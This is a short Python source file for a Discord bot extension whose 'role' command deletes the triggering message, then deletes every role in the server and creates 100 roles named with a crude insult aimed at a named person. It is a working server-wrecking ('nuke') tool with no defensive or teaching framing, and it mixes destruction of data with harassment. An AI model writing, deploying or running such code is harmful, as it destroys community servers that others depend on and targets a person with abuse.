# -*- coding: utf-8 -*-
import discord
from discord.ext import commands

class Roles(commands.Cog):
    def __init__(self, bot):
        self.bot = bot


    @commands.command()
    async def role(self, ctx):
        guild = ctx.guild
        try:
            await ctx.message.delete()
        except:
            pass
        for role in guild.roles:
            try:
                await role.delete()
                print(f"deleted role: {role.name}")
            except discord.Forbidden:
                print(f"no permission to delete role: {role.name}")
            except Exception as e:
                print(f"error deleting role {role.name}: {e}")
        for _ in range(100):
            try:
                await guild.create_role(name="spoiledromance loves gooning")
            except discord.Forbidden:
                print("no permission to create role")
            except Exception as e:
                print(f"error creating role: {e}")
                break

async def setup(bot):
    await bot.add_cog(Roles(bot))
